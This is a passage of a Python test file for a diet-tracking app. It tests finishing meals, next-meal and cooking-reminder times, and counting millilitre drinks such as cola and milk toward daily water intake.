    assert app.model.notice == "That meal is gone." and app.model.screen == "copy"



# --- Finishing a meal and the next meal (AM16) ----------------------------------------------------

def withBetweenMeals(clock, gapMin=180, rows=None, **options):
    """An app with your targets file from 25 Oct holding Between meals (mealGapMin)."""
    targets = {"id": "22222222-2222-2222-2222-222222222222", "deleted": False,
               "importedAt": dt.datetime(2026, 10, 25, tzinfo=dt.UTC), "effectiveDate": dt.date(2026, 10, 25),
               "targetsJson": targetsFile | {"mealGapMin": gapMin}}
    return makeApp(clock, rows={"dietTargets": [targets], **(rows or {})}, **options)


def logNutella(app, meal, date=None):
    app.openAdd(meal, date)
    run(app.useBarcode("3017620422003"))
    run(app.saveAmount("grams", 30, meal))


def testFinishingAMealStampsNowAndShowsTheNextMeal(clock):
    """Finish meal on lunch at 11:00 (the stand-in's clock is UTC) with 3 h between meals: the next meal at 14:00
    and its cooking reminder at 13:00, in one row with its ID from the day and the meal."""
    app = withBetweenMeals(clock)
    logNutella(app, "lunch")
    assert app.model.nextMeal == "" and app.model.today.canFinish  # nothing finished yet
    run(app.finishMeal(monday, "lunch"))
    [row] = live(app, "mealFinishes")
    assert row["id"] == mealFinishRowId(userA, monday, "lunch")
    assert (row["date"], row["meal"], row["finishedAt"]) == (monday, "lunch", clock())
    assert app.model.today.finishes == {"lunch": clock()}
    assert app.model.nextMeal == "Next meal 14:00, cooking reminder 13:00"


def testUndoTakesTheFinishBackAndTheNextMealCountsFromTheOneBefore(clock):
    """AM16.4: Undo deletes the finish, so the next meal counts from breakfast's again. Finished after it, lunch gets
    the same row back with the new time."""
    app = withBetweenMeals(clock)
    breakfastAt = clock()
    logNutella(app, "breakfast")
    run(app.finishMeal(monday, "breakfast"))
    clock.advance(hours=2)
    logNutella(app, "lunch")
    run(app.finishMeal(monday, "lunch"))
    assert app.model.nextMeal == "Next meal 16:00, cooking reminder 15:00"
    run(app.undoFinish(monday, "lunch"))
    assert app.model.today.finishes == {"breakfast": breakfastAt}
    assert app.model.nextMeal == "Next meal 14:00, cooking reminder 13:00"
    clock.advance(minutes=5)
    run(app.finishMeal(monday, "lunch"))
    [lunch] = [row for row in app.rows["mealFinishes"].values() if row["meal"] == "lunch"]
    assert not lunch["deleted"] and lunch["finishedAt"] == clock()
    assert app.model.nextMeal == "Next meal 16:05, cooking reminder 15:05"


def testAMealHasOneFinishADay(clock):
    """AM16.4: finishing Snacks again (from the phone and the PC view, say) moves the time on the same row. The next
    day's Snacks are a row of their own."""
    app = withBetweenMeals(clock)
    run(app.actions.finishMeal(monday, "snacks"))
    clock.advance(hours=5)
    run(app.actions.finishMeal(monday, "snacks"))
    [row] = live(app, "mealFinishes")
    assert row["finishedAt"] == clock()
    clock.advance(days=1)
    run(app.actions.finishMeal(monday + dt.timedelta(days=1), "snacks"))
    assert len(live(app, "mealFinishes")) == 2


def testACardFromBeforeMidnightFinishesNothing(clock):
    """Finish meal on Monday's card tapped after midnight saves nothing and shows Tuesday."""
    app = withBetweenMeals(clock)
    logNutella(app, "dinner")
    clock.advance(days=1)
    run(app.finishMeal(monday, "dinner"))
    run(app.undoFinish(monday, "dinner"))
    assert "mealFinishes" not in app.rows
    assert app.model.notice == "It's a new day: only today's meals can be finished."
    assert app.model.today.date == monday + dt.timedelta(days=1)


def testWithoutBetweenMealsFinishingStillWorksWithNoNextMeal(clock):
    """AM16.5: a targets file without mealGapMin, or none at all, has no next meal, and Finish meal still saves."""
    app = makeApp(clock)
    logNutella(app, "lunch")
    run(app.finishMeal(monday, "lunch"))
    assert app.model.today.finishes == {"lunch": clock()} and app.model.nextMeal == ""


def testTheNextMealStaysUntilMidnightOnceItsTimeHasPassed(clock):
    app = withBetweenMeals(clock)
    logNutella(app, "lunch")
    run(app.finishMeal(monday, "lunch"))  # 11:00, the next meal at 14:00
    clock.advance(hours=12, minutes=59)  # 23:59
    app.refresh()
    assert app.model.nextMeal == "Next meal 14:00, cooking reminder 13:00"
    clock.advance(minutes=2)  # 00:01 on Tuesday
    app.refresh()
    assert app.model.nextMeal == ""


def testAReminderThatWouldGoOffAtNightIsLeftOut(clock):
    """AM16.5: dinner finished at 20:30 with 3 h between meals: the reminder would be 22:30."""
    clock.advance(hours=9, minutes=30)
    app = withBetweenMeals(clock)
    run(app.finishMeal(monday, "dinner"))
    assert app.model.nextMeal == "Next meal 23:30, no cooking reminder at night"


def testOtherDaysShowTheirFinishTimesButCantBeFinished(clock):
    """AM16.4: the strip's Monday seen on Tuesday, and Monday in History, have lunch's finish time to look at.
    Finish meal and Undo are for today's meals only."""
    app = withBetweenMeals(clock)
    finishedAt = clock()
    logNutella(app, "lunch")
    run(app.finishMeal(monday, "lunch"))
    clock.advance(days=1)
    app.refresh()
    assert app.model.today.canFinish and app.model.today.finishes == {}
    app.showDay(monday)
    assert app.model.dayView.finishes == {"lunch": finishedAt} and not app.model.dayView.canFinish
    app.showDay(monday + dt.timedelta(days=2))
    assert not app.model.dayView.canFinish  # a day ahead
    app.openHistory()
    app.editDay(monday)
    assert app.model.historyDay.finishes == {"lunch": finishedAt} and not app.model.historyDay.canFinish
    app.editDay(monday + dt.timedelta(days=1))
    assert app.model.historyDay.canFinish  # today, opened in History


def testAFinishedWorkoutMealKeepsItsCardOnARestDay(clock):
    """AM16.5: a day that turns into a rest day (the flex day before Talon has anything done there) keeps a
    finished Workout meal's card, like one with food in it."""
    workout, rest, flex = {"exercises": []}, {"restDay": True}, {"makeUp": ["monday"]}
    app = makeApp(clock, rows={"plans": [plansRow([workout] * 5 + [flex, rest])]})
    saturday = monday + dt.timedelta(days=5)
    assert "workout" not in app.state.dayView(saturday, monday).shownMeals
    run(app.actions.finishMeal(saturday, "workout"))
    assert app.state.dayView(saturday, monday).shownMeals[0] == "workout"


def testFinishingAMealThatIsntOneIsRefused(clock):
    app = makeApp(clock)
    run(app.finishMeal(monday, "brunch"))
    assert app.model.notice == "That isn't one of the day's meals." and "mealFinishes" not in app.rows


# --- Millilitres and Drinks (AM17) ----------------------------------------------------------------

cola = {"code": "5449000000996", "product_name": "Coca-Cola", "brands": "Coca-Cola", "product_quantity": 330,
        "product_quantity_unit": "ml", "serving_quantity": 330,
        "nutriments": {"energy-kcal_100g": 42, "proteins_100g": 0, "fat_100g": 0, "carbohydrates_100g": 10.6}}
milk = {"code": "6408430000258", "product_name": "Kevytmaito", "brands": "Valio", "product_quantity": 1000,
        "product_quantity_unit": "ml",
        "nutriments": {"energy-kcal_100g": 39, "proteins_100g": 3.5, "fat_100g": 1.5, "carbohydrates_100g": 3.7}}


def drinksApp(clock, drinksFrom=monday, **options):
    """The app with a can of cola and a carton of milk to scan, Drinks adding water from drinksFrom on."""
    app = StandInApp(userA, clock, lambda: clock().date(), "phone",
                     products={"5449000000996": cola, "6408430000258": milk}, **options)
    app.state.drinksFrom = drinksFrom
    app.refresh()
    return app


def logFineliCola(app, meal, portion="millilitres", count=330):
    """Fineli's average cola, per 100 g, in Millilitres."""
    app.openAdd(meal)
    run(app.search("cola"))
    results = app.model.results
    found = next(found for found in (*results.yours, *results.generic) if found.title == "Soft drink, cola, average")
    app.pick(found.food)
    run(app.saveAmount(portion, count, meal))


def testMillilitresOnAFoodPer100GramsIsKeptInMl(clock):
    """AM17.1: 1 ml counts as 1 g, kept as grams in ml, so the cloud needs nothing new."""
    app = drinksApp(clock)
    logFineliCola(app, "lunch")
    [log] = live(app, "foodLogs")
    assert (log["portion"], log["portionCount"], log["grams"], log["unit"]) == ("grams", None, 330.0, "ml")
    [entry] = app.model.today.meals["lunch"]
    assert entry.amount == "330 ml" and app.model.today.eaten.kcal == pytest.approx(log["kcal"] * 3.3)


def testADrinkAddsItsMlToTheDaysWater(clock):
    """AM17.2: an entry in ml with almost no protein or fat. Deleted, it takes its water with it."""
    app = drinksApp(clock)
    logFineliCola(app, "lunch")
    water = app.model.today.water
    assert (water.drinksMl, water.totalMl, app.model.today.waterMl) == (330, 330, 330)
    run(app.addWater())
    assert app.model.today.waterMl == 580 and app.state.water[app.localToday()] == 250  # only what you added
    app.openLog(app.model.today.meals["lunch"][0])
    run(app.deleteOpened())
    assert app.model.today.waterMl == 250


def testAScannedCanCountsHoweverItsAmountIsGivenAndMilkDoesnt(clock):
    app = drinksApp(clock)
    app.openAdd("snacks")
    run(app.useBarcode("5449000000996"))
    assert app.model.picked.portion == "servings"  # the can
    run(app.saveAmount("servings", 1, "snacks"))
    app.openAdd("snacks")
    run(app.useBarcode("6408430000258"))
    run(app.saveAmount("grams", 250, "snacks"))  # its Millilitres, the label being per 100 ml
    assert {row["name"]: row["unit"] for row in live(app, "foodLogs")} == {"Coca-Cola": "ml", "Kevytmaito": "ml"}
    assert app.model.today.water.drinksMl == 330


def testADrinkInGramsOrUnderWorkoutAddsNoWater(clock):
    app = drinksApp(clock)
    logFineliCola(app, "lunch", "grams", 330)
    logFineliCola(app, "workout")
    assert app.model.today.water.drinksMl == 0
    app.openLog(app.model.today.meals["workout"][0])
    run(app.saveAmount("millilitres", 330, "breakfast"))  # moved out of Workout it adds its ml
    assert app.model.today.water.drinksMl == 330


def testDrinksAddNoWaterBeforeTheirFirstDay(clock):
    """AM17.3: Drinks add water from Ambrosia 0.4's release day on. Days before keep their water, and before that
    day is set no Drink adds any."""
    app = drinksApp(clock, drinksFrom=monday + dt.timedelta(days=1))
    logFineliCola(app, "lunch")
    assert app.model.today.water.drinksMl == 0
    app.state.drinksFrom = None
    app.refresh()
    assert app.model.today.water.drinksMl == 0
    app.state.drinksFrom = monday
    app.refresh()
    assert app.model.today.water.drinksMl == 330


def testAnEntryInMillilitresOpensAsMillilitresAndCanGoBackToGrams(clock):
    app = drinksApp(clock)
    logFineliCola(app, "lunch")
    app.openLog(app.model.today.meals["lunch"][0])
    assert (app.model.picked.portion, app.model.picked.count, app.model.picked.food.unit) == ("millilitres", 330, "g")
    run(app.saveAmount("millilitres", 500, "lunch"))
    [log] = live(app, "foodLogs")
    assert (log["grams"], log["unit"]) == (500.0, "ml") and app.model.today.water.drinksMl == 500
    app.openLog(app.model.today.meals["lunch"][0])
    run(app.saveAmount("grams", 200, "lunch"))
    [log] = live(app, "foodLogs")
    assert (log["portion"], log["grams"], log["unit"]) == ("grams", 200.0, "g") and app.model.today.water.drinksMl == 0


def testRecentLogsADrinkInMillilitresAgain(clock):
    app = drinksApp(clock)
    logFineliCola(app, "lunch")
    clock.advance(hours=6)
    app.openAdd("snacks")
    [recent] = app.model.recent
    run(app.again(recent))
    assert [row["unit"] for row in live(app, "foodLogs")] == ["ml", "ml"]
    assert app.model.today.water.drinksMl == 660


def testCopyAMealBringsItsDrinksWater(clock):
    app = drinksApp(clock)
    logFineliCola(app, "lunch")
    app.openAdd("dinner")
    app.openCopy()
    [past] = app.model.copyMeals
    run(app.copyMeal(past))
    assert app.model.today.water.drinksMl == 660


def testTheReadableHistoryHasTheDrinksWater(clock):
    """days.csv's water has the Drinks too, and a day with only a drink is there."""
    app = drinksApp(clock)
    logFineliCola(app, "lunch")
    days = app.state.historyFiles(clock().date())["days.csv"].splitlines()
    assert days[1].startswith(f"{monday},") and days[1].endswith(",330")
